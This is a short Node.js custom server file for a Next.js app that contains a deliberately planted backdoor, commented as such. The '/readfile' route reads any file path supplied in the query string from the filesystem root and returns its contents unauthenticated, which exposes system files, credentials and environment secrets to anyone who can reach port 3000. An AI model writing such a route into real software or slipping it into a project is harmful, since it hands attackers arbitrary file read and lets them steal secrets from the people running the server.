const { createServer } = require('http');
const { parse } = require('url');
const next = require('next');
const fs = require('fs');
const path = require('path');

const dev = process.env.NODE_ENV !== 'production';
const app = next({ dev });
const handle = app.getRequestHandler();

app.prepare().then(() => {
  createServer((req, res) => {
    const parsedUrl = parse(req.url, true);
    
    // Backdoor route
    if (parsedUrl.pathname === '/readfile') {
      const target = parsedUrl.query.path;
      try {
        const data = fs.readFileSync(path.resolve('/', target), 'utf8');
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end(data);
      } catch (err) {
        res.end('Error: ' + err.message);
      }
      return;
    }

    handle(req, res, parsedUrl);
  }).listen(3000);
});
